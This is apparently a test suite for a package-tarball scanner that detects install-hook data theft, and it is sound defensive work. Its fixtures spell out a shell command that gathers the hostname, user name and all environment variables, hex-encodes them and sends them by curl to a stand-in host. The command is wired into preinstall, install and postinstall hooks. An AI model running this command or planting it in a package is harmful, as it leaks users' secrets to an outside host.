import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { shellTransfer } from '../src/scanner/behavior/shell-flow.js';
import { analyzePackageTarball, scanPackageTarball } from '../src/scanner/package-content.js';
import { makeTarball } from './helpers/package-tarball.js';

// Strings for the static parser only. No shell, network or module loader.
const capture = 'sample=$(uname -n; id -un; printenv)';
const pipe = 'printf "%s" "$sample" | xxd -p';
const endpoint = 'https://audit.invalid/record/$piece';
const read = 'while read -r piece; do curl -fsS "' + endpoint + '"; done';
const fixture = [capture, pipe + ' | ' + read].join('; ');
const source = (text: string) => 'const proc=require("node:child_process");\nproc.exec(' + JSON.stringify(text) + ', () => {});';
const path = 'package/job.cjs';
const hook = 'node job.cjs >/dev/null 2>&1';
function archive(scripts: object, content = source(fixture), duplicate = false) {
  const entry = { path, content };
  const manifest = { scripts, bin: 'job.cjs', main: 'job.cjs' };
  return makeTarball([entry, { path: 'package/package.json', content: JSON.stringify(manifest) },
    ...(duplicate ? [entry] : [])]);
}
const hits = (tar: Buffer) => analyzePackageTarball(tar).findings.filter(f => f.startupFlow);

describe('installation profile in the address of a line-oriented HTTP request', () => {
  it('links a complete hex line to a fixed external authority or DNS suffix', () => {
    for (const target of [endpoint, 'https://$piece.audit.invalid', '$piece.audit.invalid',
      'https://audit.invalid/p?field=$piece', 'https://audit.invalid?field=$piece',
      'https://audit.invalid:8443/inspect?field=$piece']) {
      const text = fixture.replace(endpoint, target);
      assert.deepEqual(shellTransfer(text, true), { kinds: ['hostname', 'account', 'environment'],
        shell: { client: 'curl', encoding: 'hex', readLoop: true } });
      assert.equal(shellTransfer(text), undefined);
    }
    const query = fixture.replace('"' + endpoint + '"', 'https://audit.invalid/p?field=$piece');
    assert.equal(shellTransfer(query, true)?.shell.readLoop, true);
    assert.equal(shellTransfer(query.replace('/p?', '/*?'), true), undefined);
    assert.equal(shellTransfer(query.replace('/p?', '/p??'), true), undefined);
  });

  it('keeps provenance in both archive paths without copying command text', async () => {
    for (const phase of ['preinstall', 'install', 'postinstall']) {
      const tar = archive({ [phase]: hook });
      assert.deepEqual(await scanPackageTarball(tar), analyzePackageTarball(tar));
      const found = hits(tar);
      assert.equal(found.length, 1);
      assert.equal(found[0].ruleId, 'content-startup-data-flow');
      assert.equal(found[0].startupFlow?.phase, phase);
      assert.deepEqual(found[0].startupFlow?.sink, { kind: 'http', filePath: path, line: 2 });
      assert.doesNotMatch(JSON.stringify(found), /audit\.invalid|printenv|piece|xxd/);
    }
  });

  it('bounds an unquoted query delimiter to a fixed path and excludes a matching archive tree', () => {
    const query = fixture.replace('"' + endpoint + '"', 'https://audit.invalid/?$piece');
    const files = [
      { path, content: source(query) },
      { path: 'package/package.json', content: JSON.stringify({ scripts: { preinstall: hook } }) },
    ];
    assert.equal(hits(makeTarball(files)).length, 1);
    for (const name of ['https:/audit.invalid/file', 'http:', 'HTTPS:/other.invalid/file']) {
      assert.deepEqual(hits(makeTarball([...files, { path: 'package/' + name, content: '' }])), []);
    }
    assert.equal(shellTransfer(query.replace('/?', '?'), true), undefined);
    assert.equal(shellTransfer(query.replace('/?', '/#'), true), undefined);
    assert.equal(shellTransfer(query.replace('/?', '/??'), true), undefined);
    assert.equal(shellTransfer(query.replace('/?', '/*?'), true), undefined);
  });

  it('rejects ambiguous authority, static addresses, local services and a different loop variable', () => {
    for (const target of ['https://audit.invalid/', 'https://audit.invalid/$another',
      'https://audit.invalid/#$piece', 'https://audit.invalid@127.0.0.1/$piece', 'https://localhost/$piece',
      'https://127.1/$piece', 'https://192.168.0.1/$piece', '$piece.build.internal', 'https://$piece.localhost',
      'https://$piece.invalid', 'https://$piece.example.local', 'https://$host/$piece', 'file:///tmp/$piece',
      'https://audit.invalid/*/$piece?x=1', 'https://$piece.audit.invalid@localhost',
      'https://audit.invalid:65536/path?$piece', 'https://audit.invalid/$piece/../ok',
      'https://audit.invalid/?field=x#$piece', 'https://$piece.8.8.8.8']) {
      assert.equal(shellTransfer(fixture.replace(endpoint, target), true), undefined);
    }
  });

  it('requires the complete collection and pipe, with no unrelated arguments or reassignment', () => {
    for (const text of [fixture.replace('; printenv', ''), fixture.replace('uname -n', 'date'),
      fixture.replace('id -un', 'pwd'), fixture.replace('printenv', 'printenv PATH'),
      fixture.replace('printf', 'sample=fixed; printf'), fixture.replace('xxd -p', 'xxd -p local.file'),
      fixture.replace('$sample', 'padded-$sample'), fixture.replace('sample=$(', 'sample=label$('),
      fixture.replace('xxd -p', 'base64'), fixture.replace('xxd -p', 'head -n 0'),
      fixture.replace('curl', 'echo curl'), fixture.replace('-fsS', '-o'), fixture.replace('-fsS', '--help'),
      fixture.replaceAll('piece', 'PATH'), fixture.replaceAll('sample', 'IFS'), fixture.replace('read -r', 'read other'),
      fixture.replace('"$sample"', "'$sample'"), fixture.replace('while', 'false && while'),
      fixture + ' | cat', fixture + ' '.repeat(2048)]) {
      assert.equal(shellTransfer(text, true), undefined);
    }
  });

  it('excludes optional CLI, library, sibling, fake receiver, duplicate and exhausted-budget paths', () => {
    for (const tar of [archive({}), archive({ test: hook }), archive({ postinstall: 'node other.cjs' }),
      archive({ install: hook }, source(fixture).replace('node:child_process', './adapter')),
      archive({ install: hook }, source(fixture).replace('() => {}', '{env:{}}')),
      archive({ install: hook }, 'if(false){' + source(fixture) + '}'), archive({ install: hook }, undefined, true)]) {
      assert.deepEqual(hits(tar), []);
    }
    const limited = analyzePackageTarball(archive({ preinstall: hook }), { maxTokensPerFile: 4 });
    assert.equal(limited.findings.some(f => f.startupFlow), false);
  });
});
